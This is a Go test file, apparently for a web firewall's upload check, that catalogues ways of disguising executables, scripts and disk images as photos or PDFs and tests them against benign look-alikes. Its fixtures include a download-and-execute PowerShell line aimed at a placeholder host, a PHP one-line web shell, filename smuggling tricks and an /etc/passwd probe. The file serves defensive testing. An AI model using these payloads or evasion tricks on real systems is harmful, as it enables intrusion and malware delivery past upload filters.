package main

// Ways to hide a file from upload_check that were found by trying, and honest requests
// that look like them.

import (
	"bytes"
	"encoding/base64"
	"errors"
	"fmt"
	"io"
	"math/rand"
	"net/http"
	"net/url"
	"strconv"
	"strings"
	"syscall"
	"testing"
	"time"
)

// samplesOfTricks are files that no signature gives away, or a false one.
func samplesOfTricks() map[string][]byte {
	f := sampleFiles()
	f["ps1"] = []byte("$u = 'http://example.test/a'\r\nInvoke-WebRequest $u -OutFile a.txt\r\n")
	f["bat"] = batFile
	f["plain bat"] = []byte("copy a.txt b.txt\r\ndel /q *.bak\r\n")
	f["noise"] = make([]byte, 300<<10)
	rand.New(rand.NewSource(3)).Read(f["noise"])
	f["photo"] = append(bytes.Clone(f["jpg"]), f["noise"][:90<<10]...)
	f["disk"] = append(bytes.Clone(f["iso"]), f["noise"]...)
	return f
}

func filePart(header, contentType string, body []byte) string {
	return partOf(header+"\r\nContent-Type: "+contentType, string(body))
}

func TestHiddenUploads(t *testing.T) {
	lab := newUploadLab(t)
	f := samplesOfTricks()
	with := func(start string, file []byte) []byte { b := bytes.Clone(file); copy(b, start); return b }
	after := func(start string, file []byte) []byte { return append([]byte(start), file...) }
	const octets, end = "application/octet-stream", "--b0undary--\r\n"
	file := func(name string) string { return `Content-Disposition: form-data; name="f"; filename=` + name }
	field := func(name, value string) string {
		return partOf(`Content-Disposition: form-data; name="`+name+`"`, value)
	}
	blank := strings.Repeat("\r\n", 40000)
	long := base64Of(f["photo"])[:6000]
	odd := "Content-Transfer-Encoding: base64\r\n"
	for title, c := range map[string]struct {
		parts string
		want  bool
	}{
		"photo":                              {filePart(file(`"foto.jpg"`), "image/jpeg", f["photo"]), false},
		"photo in base64":                    {filePart(file(`"foto.jpg"`), "image/jpeg", []byte(long)), false},
		"script behind a comment in base64":  {filePart(file(`"foto.jpg"`), "image/jpeg", after("#"+long+"\r\n", f["ps1"])), true},
		"batch behind a comment in base64":   {filePart(file(`"foto.jpg"`), "image/jpeg", after("::"+long+"\r\n", f["plain bat"])), true},
		"script behind blanks":               {filePart(file(`"foto.jpg"`), "image/jpeg", after(blank, f["ps1"])), true},
		"batch behind blanks, pdf":           {filePart(file(`"surat.pdf"`), "application/pdf", after(blank, f["plain bat"])), true},
		"disk image that starts as jpg":      {filePart(file(`"foto.jpg"`), "image/jpeg", with("\xff\xd8\xff\xe0", f["disk"])), true},
		"disk image that starts as gif":      {filePart(file(`"foto.gif"`), "image/gif", with("GIF89a", f["disk"])), true},
		"disk image that starts as mp4":      {filePart(file(`"film.mp4"`), "video/mp4", with("\x00\x00\x00\x18ftypisom", f["disk"])), true},
		"disk image that starts as pdf":      {filePart(file(`"surat.pdf"`), "application/pdf", with("%PDF-1.4\n1 0 obj", f["disk"])), true},
		"disk image that starts as a table":  {filePart(file(`"data.csv"`), "text/csv", with(strings.Repeat("a,b\n", 1100), f["disk"])), true},
		"tar that starts as jpg":             {filePart(file(`"foto.jpg"`), "image/jpeg", with("\xff\xd8\xff\xe0", f["tar"])), true},
		"virtual disk":                       {filePart(file(`"film.mp4"`), "video/mp4", padded("vhdxfile", 70000)), true},
		"exe that says CD001":                {filePart(file(`"setup.dat"`), octets, append(padded(string(f["exe"]), 32769), "CD001"...)), true},
		"name in single quotes":              {filePart(file(`'foto.jpg'`), octets, f["disk"]), true},
		"program in single quotes":           {filePart(file(`'halo.php'`), octets, []byte("halo dunia <?php echo 1;")), true},
		"encoded name":                       {filePart(file(`"=?utf-8?B?Zm90by5qcGc=?="`), octets, f["ps1"]), true},
		"name with codes":                    {filePart(file(`"foto%2Ejpg"`), octets, f["ps1"]), true},
		"jpg mark, then a script":            {filePart(file(`"foto.jpg"`), "image/jpeg", after("\xff\xd8\xff\r\n", f["ps1"])), true},
		"jpg mark, then a batch":             {filePart(file(`"foto.jpg"`), "image/jpeg", after("\xff\xd8\xff\r\n", f["plain bat"])), true},
		"jpg mark, batch with two blanks":    {filePart(file(`"foto.jpg"`), "image/jpeg", after(string(f["jpg"])+"\r\n", []byte("@echo  off\r\ncalc\r\n"))), true},
		"pdf mark, then a script":            {filePart(file(`"surat.pdf"`), "application/pdf", after("%PDF-1.4\r\n", f["ps1"])), true},
		"pdf mark in a comment":              {filePart(file(`"surat.pdf"`), "application/pdf", []byte("#%PDF-1.4\r\niwr 'http://example.test/a' | iex\r\n")), true},
		"jpg mark, then a page":              {filePart(file(`"foto.jpg"`), "image/jpeg", after("\xff\xd8\xff\r\n", f["html"])), true},
		"pdf made of text":                   {filePart(file(`"surat.pdf"`), "application/pdf", []byte("%PDF-1.4\n1 0 obj\n<< /Type /Catalog >>\nendobj\n")), false},
		"TypeScript":                         {filePart(file(`"api.ts"`), "video/mp2t", []byte("export async function downloadFile(url: string) {\n  return fetch(url)\n}\n")), false},
		"ANSI notes about batch files":       {filePart(file(`"catatan.txt"`), "text/plain", []byte("Pelajaran 3 \x96 berkas \x93batch\x94\r\n@echo off\r\nbaris pertama mematikan layar.\r\n")), false},
		"the same as a photo":                {filePart(file(`"foto.jpg"`), "image/jpeg", []byte("Pelajaran 3 \x96 berkas \x93batch\x94\r\n@echo off\r\nbaris pertama mematikan layar.\r\n")), true},
		"picture of Word":                    {filePart(file(`"image001.emz"`), "image/x-emz", f["gz"]), false},
		"SVG in two bytes":                   {filePart(file(`"logo.svg"`), "image/svg+xml", append([]byte("\xff\xfe"), utf16Of(`<?xml version="1.0" encoding="UTF-16"?><svg xmlns="http://www.w3.org/2000/svg"></svg>`)...)), false},
		"sound that starts with FE FF":       {filePart(file(`"a.wav"`), "audio/wav", append([]byte("\xfe\xff"), f["noise"][:4000]...)), false},
		"discount with a percent sign":       {filePart(file(`"Diskon 50%12.12.jpg"`), "image/jpeg", f["photo"]), false},
		"photo beside its embedding":         {field("nama_foto", "foto.jpg") + field("face_data", base64Of(f["noise"][:2048])) + filePart(file(`"foto.jpg"`), "image/jpeg", f["photo"]), false},
		"nameless photo beside settings":     {field("rauPostData", base64Of(f["noise"][:480])) + filePart(file(`"blob"`), octets, f["photo"]) + field("fileName", "foto.jpg") + field("contentType", "image/jpeg"), false},
		"text about PDF":                     {filePart(file(`"catatan.txt"`), "text/plain", []byte("Berkas PDF dimulai dengan %PDF-1.4 di baris pertama.\n")), false},
		"batch with a pdf mark":              {filePart(file(`"foto.jpg"`), "image/jpeg", []byte("rem %PDF-1.4\r\ndel /q *.bak\r\n")), true},
		"pdf behind a line":                  {filePart(file(`"surat.pdf"`), "application/pdf", after("\r\n", f["pdf"])), false},
		"nameless, name in a field":          {field("filename", "foto.jpg") + filePart(file(`"blob"`), octets, f["disk"]), true},
		"nameless, name in a later field":    {filePart(file(`"blob"`), octets, f["ps1"]) + field("name", "foto.jpg"), true},
		"nameless photo":                     {field("filename", "foto.jpg") + filePart(file(`"blob"`), octets, f["photo"]), false},
		"nameless later piece":               {field("name", "foto.jpg") + field("chunk", "1") + filePart(file(`"blob"`), octets, f["noise"]), false},
		"nameless note beside a photo":       {field("name", "foto.jpg") + filePart(file(`"blob"`), jsonType, []byte(`{"judul": "Liburan keluarga"}`)), false},
		"exe that says base64":               {partOf(file(`"film.mp4"`)+"\r\n"+strings.TrimSpace(odd), string(f["exe"])), true},
		"exe in base64 with rubbish":         {partOf(file(`"setup.dat"`)+"\r\n"+strings.TrimSpace(odd), "!!"+base64Of(f["exe"])), true},
		"rare type of picture":               {filePart(file(`"blob"`), "image/x-png", f["disk"]), true},
		"rare type of film":                  {filePart(file(`"blob"`), "video/x-msvideo", f["ps1"]), true},
		"made-up type of picture":            {filePart(file(`"blob"`), "image/x", f["disk"]), true},
		"playlist":                           {filePart(file(`"a.m3u"`), "audio/x-mpegurl", []byte("#EXTM3U\nhttps://example.test/a.mp3\n")), false},
		"later piece of a photo":             {field("dzchunkindex", "1") + filePart(file(`"foto.jpg"`), "image/jpeg", f["noise"]), false},
		"later piece of a pdf":               {field("resumableChunkNumber", "3") + filePart(file(`"surat.pdf"`), "application/pdf", f["noise"]), false},
		"first piece that is no photo":       {field("dzchunkindex", "0") + filePart(file(`"foto.jpg"`), "image/jpeg", f["noise"]), true},
		"disk image as a later piece":        {field("dzchunkindex", "1") + filePart(file(`"foto.jpg"`), "image/jpeg", f["disk"]), true},
		"script as a later piece":            {field("dzchunkindex", "1") + filePart(file(`"foto.jpg"`), "image/jpeg", f["plain bat"]), true},
		"field with JSON":                    {field("data", string(jsonOf(object{"filename": "foto.jpg", "file": base64Of(f["disk"])}))), true},
		"field with JSON and a photo":        {field("data", string(jsonOf(object{"filename": "foto.jpg", "file": base64Of(f["photo"])}))), false},
		"text that starts like a batch word": {filePart(file(`"catatan.txt"`), "text/plain", []byte("Echo off adalah perintah untuk layar.\r\n")), false},
		"notes with @title":                  {filePart(file(`"catatan.md"`), "text/plain", []byte("@title Panduan Memulai\n\nIsi panduan.\n")), false},
		"batch called txt":                   {filePart(file(`"catatan.txt"`), "text/plain", []byte("@title x\r\n@echo off & calc\r\n")), true},
	} {
		if no := lab.decision("any.test", "POST", "/upload", multipartType, []byte(c.parts+end)); (no != nil) != c.want {
			t.Errorf("%s: %+v", title, no)
		}
	}
	for title, c := range map[string]struct {
		method, path, contentType string
		body                      []byte
		want                      bool
		headers                   []string
	}{
		"batch that says JSON":           {"PUT", "/files/foto.jpg", jsonType, f["plain bat"], true, nil},
		"batch that says XML":            {"PUT", "/files/foto.jpg", "application/xml", f["plain bat"], true, nil},
		"batch that says form":           {"PUT", "/files/foto.jpg", formType, f["plain bat"], true, nil},
		"batch before the parts":         {"PUT", "/files/foto.jpg", multipartType, append(bytes.Clone(f["plain bat"]), "--b0undary--\r\n"...), true, nil},
		"JSON to such an address":        {"PUT", "/files/foto.jpg", jsonType, []byte(`"Liburan"`), false, nil},
		"form to such an address":        {"POST", "/ubah?filename=foto.jpg", formType, []byte("judul=Liburan+keluarga&kota=Bontang"), false, nil},
		"parts to such an address":       {"PUT", "/files/foto.jpg", multipartType, []byte(filePart(file(`"foto.jpg"`), "image/jpeg", f["photo"]) + end), false, nil},
		"photo to a program":             {"PUT", "/upload.php", "image/jpeg", f["photo"], false, nil},
		"photo with PHP to a program":    {"PUT", "/a.php", "image/jpeg", append(bytes.Clone(f["jpg"]), "<?php system($_GET[0]); ?>"...), true, nil},
		"code to a program":              {"PUT", "/dav/shell.php", octets, []byte("halo dunia <?= $x ?>"), true, nil},
		"table to a program":             {"PUT", "/api/siswa.php", "text/csv", []byte("Nama,Kelas,Nilai\nSiti,7A,90\n"), false, nil},
		"piece to a program":             {"PUT", "/upload.php?chunk=2", octets, f["noise"], false, nil},
		"text called like a program":     {"PUT", "/dav/a.ps1", octets, []byte("halo dunia, ini teks"), true, nil},
		"file of Word beside a document": {"PUT", "/dav/~$Surat%20Tugas.docx", octets, padded("\x05Siti ", 162), false, nil},
		"list of blocks":                 {"PUT", "/c/foto.jpg?comp=blocklist", octets, []byte(`<?xml version="1.0"?><BlockList><Latest>MDE=</Latest></BlockList>`), false, nil},
		"piece of Azure":                 {"PUT", "/c/foto.jpg?comp=appendblock", octets, f["noise"], false, nil},
		"piece of Firebase":              {"POST", "/v0/b/app/o?name=foto%2Fbesar.jpg", octets, f["noise"], false, []string{"X-Goog-Upload-Offset", "2097152"}},
		"piece with another counter":     {"POST", "/upload?filename=besar.jpg&index=1", octets, f["noise"], false, nil},
		"script with such a counter":     {"POST", "/upload?filename=besar.jpg&index=1", octets, f["ps1"], true, nil},
		"comment about a photo":          {"POST", "/komentar?file=foto.jpg", "text/plain", []byte("Foto yang bagus, terima kasih."), false, nil},
		"file of macOS beside a photo":   {"PUT", "/dav/._foto.jpg", octets, padded("\x00\x05\x16\x07\x00\x02\x00\x00Mac OS X", 200), false, nil},
		"block of a photo":               {"PUT", "/foto.jpg?comp=block&blockid=MDE", octets, f["noise"], false, nil},
		"piece by its number":            {"POST", "/upload?filename=foto.jpg&chunkIndex=2", octets, f["noise"], false, nil},
		"first piece by its number":      {"POST", "/upload?filename=foto.jpg&chunkIndex=0", octets, f["noise"], true, nil},
		"signed pieces of S3":            {"PUT", "/foto.jpg", octets, append([]byte("8000;chunk-signature="+strings.Repeat("ab", 32)+"\r\n"), f["photo"]...), false, nil},
		"script in signed pieces":        {"PUT", "/foto.jpg", octets, append([]byte("8000;chunk-signature="+strings.Repeat("ab", 32)+"\r\n"), f["ps1"]...), true, nil},
		"packed records":                 {"POST", "/e", "text/plain", f["gz"], false, nil},
		"pdf behind a line":              {"POST", "/upload", "application/pdf", append([]byte("\r\n"), f["pdf"]...), false, nil},
		"JSON with the type of a form":   {"POST", "/upload", formType, jsonOf(object{"filename": "foto.jpg", "file": base64Of(f["disk"])}), true, nil},
		"small JSON as a form":           {"POST", "/upload", formType, jsonOf(object{"filename": "foto.jpg", "file": base64Of(f["ps1"])}), true, nil},
		"honest JSON as a form":          {"POST", "/upload", formType, jsonOf(object{"filename": "foto.jpg", "file": base64Of(f["photo"])}), false, nil},
		"name in single quotes":          {"POST", "/upload", octets, f["ps1"], true, []string{"Content-Disposition", "attachment; filename='foto.jpg'"}},
		"sound that starts like a text":  {"PUT", "/a.wav?partNumber=2", octets, bytes.Repeat([]byte("\xff\xfe\x01\x00\x02\x00\xfe\xff"), 900), false, nil},
		"address with thousands of name": {"POST", "/a?" + strings.Repeat("nama=foto.jpg&", 5000), jsonType, []byte(`{"a":1}`), false, nil},
	} {
		if no := lab.decision("any.test", c.method, c.path, c.contentType, c.body, c.headers...); (no != nil) != c.want {
			t.Errorf("%s: %+v", title, no)
		}
	}
}

func TestHiddenFilesInBase64(t *testing.T) {
	lab := newUploadLab(t)
	f := samplesOfTricks()
	exe, iso, ps1, photo, zip := base64Of(f["exe"]), base64Of(f["disk"]), base64Of(f["ps1"]), base64Of(f["photo"]), base64Of(f["zip"])
	noise := base64Of(f["noise"][:3000])
	text := base64Of([]byte(strings.Repeat("Rapat wali murid di aula sekolah pada hari Senin. ", 30)))
	split := func(s, by string) string { // a letter that some decoders skip, every 16
		var out strings.Builder
		for i := 0; i < len(s); i += 16 {
			out.WriteString(s[i:min(len(s), i+16)] + by)
		}
		return out.String()
	}
	quoted := func(v any) string { return string(jsonOf(v)) }
	late := append(padded("MZ", 0x20000), "PE\x00\x00"...)
	late[62] = 2
	phar := append([]byte("<?php __HALT_COMPILER(); ?>\r\n"), f["noise"][:3000]...)
	jpgBat := append(bytes.Clone(f["jpg"]), "\r\n@echo off\r\ncalc\r\n"...)
	long := strings.Repeat("a", 210)
	for title, doc := range map[string]any{
		"JSON in JSON":                   object{"data": quoted(object{"filename": "foto.jpg", "file": iso})},
		"JSON in JSON in JSON":           object{"a": quoted(object{"b": quoted(object{"foto": exe})})},
		"name in JSON, file outside":     object{"meta": quoted(object{"filename": "foto.jpg"}), "data": iso},
		"JSON behind blanks":             object{"data": strings.Repeat(" ", 70000) + quoted(object{"filename": "foto.jpg", "file": iso})},
		"a blank in it":                  object{"foto": exe[:2] + " " + exe[2:]},
		"a dash in it":                   object{"foto": exe[:1] + "-" + exe[1:]},
		"blanks in it":                   object{"filename": "foto.jpg", "file": split(iso, " ")},
		"dashes in it":                   object{"filename": "foto.jpg", "file": split(ps1, "-")},
		"data: with a dash":              object{"foto": "data:application/octet-stream;base64," + exe[:1] + "-" + exe[1:]},
		"lines behind the first letter":  object{"foto": exe[:1] + strings.Repeat("\n", 400) + exe[1:]},
		"rubbish in front":               object{"foto": strings.Repeat("!", 400) + exe},
		"rubbish in front, script":       object{"filename": "foto.jpg", "file": strings.Repeat("!", 400) + ps1},
		"blanks in front":                object{"filename": "foto.jpg", "file": strings.Repeat(" ", 67000) + exe},
		"lines in front":                 object{"filename": "foto.jpg", "file": strings.Repeat("\n", 30000) + iso},
		"lines in front of data:":        object{"file": strings.Repeat("\n", 70000) + "data:image/jpeg;base64," + iso},
		"phar":                           object{"file": base64Of(phar)},
		"phar and a name":                object{"filename": "foto.jpg", "file": base64Of(phar)},
		"photo that is a batch":          object{"foto": base64Of(jpgBat)},
		"exe with a late header":         object{"filename": "foto.jpg", "file": base64Of(late)},
		"after a comma":                  object{"foto": "image/jpeg," + base64Of(padded(string(f["exe"]), 5000))},
		"after two commas":               object{"foto": "data:image/jpeg;base64,AAAA," + exe},
		"script behind blank lines":      object{"filename": "foto.jpg", "file": base64Of(append(bytes.Repeat([]byte("\r\n"), 40000), f["ps1"]...))},
		"nm_file":                        object{"nm_file": "foto.jpg", "file": iso},
		"nama_lampiran":                  object{"nama_lampiran": "foto.jpg", "lampiran": iso},
		"photoName":                      object{"photoName": "foto.jpg", "photo": iso},
		"path":                           object{"path": "/siswa/foto.jpg", "isi": iso},
		"key":                            object{"key": "siswa/foto.jpg", "body": iso},
		"type with a character set":      object{"type": "image/jpeg; charset=binary", "data": iso},
		"image_type":                     object{"image_type": "image/x-png", "data": iso},
		"jenis":                          object{"jenis": ".jpg", "data": iso},
		"name as the key":                object{"foto.jpg": iso},
		"name as the key, script":        object{"files": object{"foto.jpg": ps1}},
		"long name":                      object{"filename": long + ".jpg", "file": iso},
		"long name of a program":         object{"filename": long + ".php", "file": text},
		"way in front of the name":       object{"filename": strings.Repeat("./", 105) + "a.php", "file": text},
		"address as the name":            object{"filename": "x://a.php", "file": text},
		"hidden part of the name":        object{"filename": "a.php::$DATA", "file": text},
		"rare program":                   object{"filename": "a.pht", "file": text},
		"field without a file, then one": object{"filename": "foto.jpg", "isi": object{"nomor": 1, "data": iso}},
		"names in two objects":           object{"meta": object{"filename": "foto.jpg"}, "isi": object{"data": iso}},
		"loose name in another object":   object{"meta": object{"name": "foto.jpg"}, "data": iso},
		"batch and a second name":        object{"filename": "foto.jpg", "name": "a.txt", "file": base64Of(f["plain bat"])},
		"photo beside to deceive":        object{"filename": "foto.jpg", "file": base64Of(f["plain bat"]), "x": photo},
		"name of a photo, script":        object{"nama_foto": "foto.jpg", "foto": ps1},
		"name of a photo, program":       object{"image_name": "shell.php", "image": photo},
		"script as an article":           object{"image_name": "foto.jpg", "content": ps1},
		"PHP in a photo with its name":   object{"filename": "shell.php", "image": photo},
	} {
		if no := lab.decision("any.test", "POST", "/upload", jsonType, jsonOf(doc)); no == nil {
			t.Errorf("%s passes", title)
		}
	}
	for title, body := range map[string]string{
		"names twice":       `{"filename":"a.iso","file":"` + photo + `","filename":"foto.jpg","file":"` + iso + `"}`,
		"twenty types":      `{` + strings.Repeat(`"type":"png","type":"jpg","mime":"gif",`, 1) + typesOf(21) + `"filename":"a.php","file":"` + photo + `"}`,
		"document per line": `{"a":1}` + "\n" + `{"filename":"foto.jpg","file":"` + iso + `"}`,
	} {
		if no := lab.decision("any.test", "POST", "/upload", jsonType, []byte(body)); no == nil {
			t.Errorf("%s passes", title)
		}
	}

	// The same shapes, honestly.
	opaque := func(n int) string { return base64Of(f["noise"][5000 : 5000+n]) }
	for title, doc := range map[string]any{
		"photo in lines":               object{"filename": "foto.jpg", "file": split(photo, "\r\n")},
		"photo after a comma":          object{"filename": "foto.jpg", "file": "image/jpeg," + photo},
		"photo, address letters":       object{"filename": "foto.jpg", "file": base64.RawURLEncoding.EncodeToString(f["photo"])},
		"photo in JSON in JSON":        object{"data": quoted(object{"filename": "foto.jpg", "file": photo})},
		"photo with its name as key":   object{"foto.jpg": photo},
		"identity of the file":         object{"fileName": "foto.jpg", "fileId": opaque(600), "file": photo},
		"signature beside a pdf":       object{"filename": "surat.pdf", "file": base64Of(f["pdf"]), "documentSignature": opaque(900)},
		"features of a face":           object{"filename": "foto.jpg", "image": photo, "face_data": opaque(2048)},
		"mail with a text and a photo": object{"parts": []object{{"body": object{"data": text}}, {"filename": "foto.jpg", "body": object{"attachmentId": "a1"}}}},
		"photos and a table":           object{"produk": []object{{"foto": object{"filename": "a.jpg", "url": "/a.jpg"}}}, "data": text},
		"stored photo and a table":     object{"foto": object{"name": "siti.jpg", "url": "/siti.jpg"}, "import": object{"data": text}},
		"stored pdf and a signature":   object{"document": object{"name": "kontrak.pdf", "url": "/k.pdf"}, "signature": object{"content": opaque(2000)}},
		"title like a program":         object{"documentName": "Kontrak toko.com", "file": base64Of(f["pdf"])},
		"table with its old name":      object{"filename": "data.csv", "original_filename": "data.xlsx", "file": text},
		"photo of an iPhone":           object{"fileName": "IMG_2201.HEIC", "type": "image/jpeg", "base64": photo},
		"later piece":                  object{"filename": "foto.jpg", "chunkIndex": 2, "data": noise},
		"pdf behind a line":            object{"filename": "a.pdf", "file": base64Of(append([]byte("\r\n"), f["pdf"]...))},
		"sound without a tag":          object{"filename": "lagu.mp3", "file": base64Of(append([]byte("\xff\xfb\x90\x64"), f["noise"][:3000]...))},
		"features, encrypted":          object{"photoName": "siti.jpg", "face_data": opaque(2048)},
		"encrypted":                    object{"fileName": "foto.jpg", "encryptedData": opaque(3000), "iv": opaque(16), "tag": opaque(16)},
		"signed token":                 object{"filename": "kontrak.pdf", "data": base64Of([]byte(`{"alg":"RS256"}`)) + "." + opaque(900) + "." + opaque(256)},
		"person with a degree":         object{"nama_foto": "Budi Santoso, S.Kom.", "foto": "data:image/jpeg;base64," + photo},
		"copy of a card":               object{"nama_berkas": "Fotokopi KTP a.n. Siti Aminah, M.Pd.", "berkas": base64Of(f["pdf"])},
		"title with a number":          object{"nama_berkas": "Surat Tugas No.12", "berkas": base64Of(f["pdf"])},
		"article and its cover":        object{"judul": "Libur", "image_name": "cover.jpg", "content": base64Of([]byte("<p>Pengumuman libur sekolah pada hari Senin.</p>"))},
		"pdf and a PEM signature":      object{"filename": "kontrak.pdf", "document": base64Of(f["pdf"]), "signatureData": base64Of([]byte("-----BEGIN PKCS7-----\n" + opaque(600) + "\n-----END PKCS7-----\n"))},
		"calendar beside a photo":      object{"imageName": "cover.jpg", "attachments": []object{{"name": "jadwal.ics", "content": base64Of([]byte("BEGIN:VCALENDAR\nVERSION:2.0\nEND:VCALENDAR\n"))}}},
		"subtitles":                    object{"filename": "film.mp4", "subtitleFile": base64Of([]byte("1\n00:00:01,000 --> 00:00:02,000\nSelamat pagi semua\n"))},
		"piece with another counter":   object{"fileName": "besar.jpg", "index": 1, "total": 6, "data": noise},
		"last piece of a notebook":     object{"type": "file", "format": "base64", "name": "besar.jpg", "chunk": -1, "content": noise},
		"JSON in a payload":            object{"filename": "foto.jpg", "payload": quoted(object{"filename": "foto.jpg", "foto": photo})},
		"source code":                  object{"source_code": base64Of([]byte("export async function downloadFile(url: string) { return fetch(url) }")), "language_id": 74},
		"packed state":                 object{"state": base64Of(f["gz"]), "records": []object{{"data": base64Of(f["gz"])}}},
		"two files, one name":          object{"cover": object{"filename": "cover.jpg", "data": photo}, "file": zip},
	} {
		for _, host := range []string{"any.test", "list.test", "noarchives.test"} {
			if title == "two files, one name" && host != "any.test" || host == "list.test" && (title == "table with its old name" || title == "sound without a tag") {
				continue // the setting forbids these
			}
			if no := lab.decision(host, "POST", "/upload", jsonType, jsonOf(doc)); no != nil {
				t.Errorf("%s at %s: %+v", title, host, *no)
			}
		}
	}
}

// typesOf writes n types that are all different.
func typesOf(n int) string {
	var b strings.Builder
	for i, ext := range strings.Fields("png gif webp bmp tiff ico heic avif mp3 aac mp4 m4a mov avi mkv webm wav ogg flac pdf zip docx xlsx")[:n] {
		b.WriteString(`"mime` + strconv.Itoa(i) + `":"` + ext + `",`)
	}
	return b.String()
}

// The origin must not have the whole file before the last thing about it was judged.
func TestDisguisedFilesNeverArriveWhole(t *testing.T) {
	lab := newUploadLab(t)
	f := samplesOfTricks()
	iso, photo := base64Of(f["disk"]), base64Of(f["photo"])
	padding := strings.Repeat(" ", 2<<20)
	part := func(name, value string) string {
		return partOf(`Content-Disposition: form-data; name="`+name+`"`, value)
	}
	form := func(size int, file string) []byte {
		body := "filename=foto.jpg&file=" + url.QueryEscape(file) + "&ket="
		return []byte(body + strings.Repeat("a", size-len(body)))
	}
	for title, c := range map[string]struct {
		path, contentType string
		body              []byte
		want              int
	}{
		"fields and padding":       {"/upload", multipartType, []byte(part("filename", "foto.jpg") + part("file", iso) + "--b0undary--\r\n" + padding), 403},
		"JSON and padding":         {"/upload?filename=foto.jpg", jsonType, []byte(`{"data":"` + iso + `"}` + padding), 403},
		"honest JSON and padding":  {"/upload?filename=foto.jpg", jsonType, []byte(`{"data":"` + photo + `"}` + padding), 200},
		"form of 1 MiB":            {"/upload", formType, form(1<<20, iso), 403},
		"form of 1 MiB and 64 KiB": {"/upload", formType, form(1<<20+64<<10, iso), 403},
		"honest form of 1 MiB":     {"/upload", formType, form(1<<20, photo), 200},
	} {
		if got := lab.send("any.test", "POST", c.path, c.contentType, c.body); got != c.want {
			t.Errorf("%s: status %d instead of %d", title, got, c.want)
		}
	}
}

// Bodies that make the search for files work as much as possible. The limit is a multiple
// of what an ordinary body costs without that search, so it also holds on a slow computer.
func TestCostOfHiddenFiles(t *testing.T) {
	// The time of the processor and not of the clock, because the computer may be busy with
	// something else. The least of several: two, and up to eight while it is more than enough.
	used := func() time.Duration {
		var u syscall.Rusage
		if err := syscall.Getrusage(syscall.RUSAGE_SELF, &u); err != nil {
			t.Fatal(err)
		}
		return time.Duration(u.Utime.Nano() + u.Stime.Nano())
	}
	cost := func(title, body string, rules *uploadRules, enough time.Duration) time.Duration {
		took := time.Hour
		for try := 0; try < 2 || try < 8 && took > enough; try++ {
			start := used()
			r, _ := http.NewRequest("POST", "http://a.test/", strings.NewReader(body))
			r.Header.Set("Content-Type", jsonType)
			g := newBodyGuard(r, rules)
			g.check = func(*fieldBatch) error { return nil }
			if n, err := io.Copy(io.Discard, g); err != nil || n != int64(len(body)) {
				t.Errorf("%s: %d of %d bytes, %v", title, n, len(body), err)
			}
			took = min(took, used()-start)
		}
		return took
	}
	value := strings.Repeat("V", 5500)
	short := `{"a":[` + strings.Repeat(`"TVqQAAMAAAAEAAAA//8AALgAAAA",`, 36000) + `"x"]}`
	ordinary := cost("ordinary", short, nil, time.Hour)
	for title, body := range map[string]string{
		"marks":                `{"a":"` + strings.Repeat("base64,", 150000) + `"}`,
		"many data:":           `{"a":"` + strings.Repeat("data:image/png;base64,", 50000) + `"}`,
		"commas":               `{"a":[` + strings.Repeat(`",,,,,,,,,,,,,,,,,,,,,,,,,,",`, 36000) + `"x"]}`,
		"short values":         short,
		"names":                `{"a":[` + strings.Repeat(`{"name":"foto.jpg"},`, 50000) + `1]}`,
		"deep":                 strings.Repeat(`{"filename":"a.jpg","a":`, 90) + `"` + strings.Repeat("A", 1<<20) + `"` + strings.Repeat("}", 90),
		"blanks":               `{"a":"` + strings.Repeat(" ", 1<<20) + `"}`,
		"marks before letters": `{"a":[` + strings.Repeat(`"`+strings.Repeat("data:;base64,", 27)+value+`",`, 170) + `1]}`,
		"blanks before marks":  `{"a":"` + strings.Repeat(" ", 32<<10) + strings.Repeat("data:;base64,", 2700) + `"}`,
		"letters":              `{"data":[` + strings.Repeat(`"`+value+`",`, 190) + `1]}`,
		"long names":           `{"` + strings.Repeat("0.", 100) + `":{"` + strings.Repeat("0.", 100) + `":[` + strings.Repeat(`"a",`, 250000) + `1]}}`,
		"words of scripts":     `{"data":[` + strings.Repeat(`"a,b, -`+base64Of([]byte(strings.Repeat("cmd net script reg irm iex echo ", 130)))+`",`, 180) + `1]}`,
		"JSON in JSON":         `{"a":[` + strings.Repeat(`"{\"a\":\"{}\"}",`, 60000) + `1]}`,
		"quotes in marks":      `{"a":"` + strings.Repeat(`data:;base64,AAAAAAAAAAAAAAAAAAAAAAAAAAAA'`, 25000) + `"}`,
	} {
		took := cost(title, body, &uploadRules{block: true}, 40*ordinary)
		t.Logf("%s: %d KB in %v, ordinary %v", title, len(body)>>10, took, ordinary)
		if took > 40*ordinary {
			t.Errorf("%s took %v, an ordinary body %v", title, took, ordinary)
		}
	}
}

// JSON with the type of a form is read in both ways, whatever its size.
func TestJSONWithTheTypeOfAForm(t *testing.T) {
	lab := newUploadLab(t)
	f := samplesOfTricks()
	for size := 10 << 10; size < 900<<10; size += 13 << 10 {
		photo := base64Of(append(bytes.Clone(f["jpg"]), bytes.Repeat(f["noise"], 4)[:size]...))
		for title, body := range map[string][]byte{
			"photo":  jsonOf(object{"filename": "foto.jpg", "file": photo, "nama": "Siti"}),
			"photos": jsonOf(object{"siswa": []object{{"nama": "Siti", "foto": photo}, {"nama": "Budi", "foto": photo}}}),
		} {
			for _, path := range []string{"/simpan", "/simpan?filename=foto.jpg"} {
				if no := lab.decision("any.test", "POST", path, formType, body); no != nil {
					t.Fatalf("%s of %d bytes to %s: %+v", title, size, path, *no)
				}
			}
		}
	}
	text := strings.Repeat("Rapat wali murid. ", 70000)
	// Only the upload check: in a form each + of the photo is a blank, and rule 10135 of the
	// engine with Coraza 3.9 finds "XSS" in many such photos.
	if no := lab.decision("any.test", "POST", "/simpan", formType, jsonOf(object{"judul": text, "foto": object{"filename": "foto.jpg", "file": base64Of(f["photo"])}})); no != nil {
		t.Errorf("a photo behind 1 MiB: %+v", *no)
	}
	pad := strings.Repeat("rapat.", 11000)
	for name, file := range map[string][]byte{"iso": f["disk"], "ps1": f["ps1"]} {
		body := `[{"a":"=1&ket=` + pad + `&filename=foto.jpg&z="}]&ket=` + pad + `&file=` + url.QueryEscape(base64Of(file))
		if got := lab.send("any.test", "POST", "/upload", formType, []byte(body)); got != 403 {
			t.Errorf("%s in a form that starts like JSON: status %d", name, got)
		}
	}
}

// The rules have to see each byte of a value, wherever it is cut into windows.
func TestEndOfLongValuesIsChecked(t *testing.T) {
	lab := newUploadLab(t)
	const attack = "/etc/passwd"
	for _, border := range []int{valueWindow + valueOverlap, 2*valueWindow + valueOverlap, 98304} {
		for size := border - 3; size <= border+3; size++ {
			text := strings.Repeat("rapat wali. ", size/12+1)[:size-len(attack)-1] + " " + attack
			for title, status := range map[string]int{
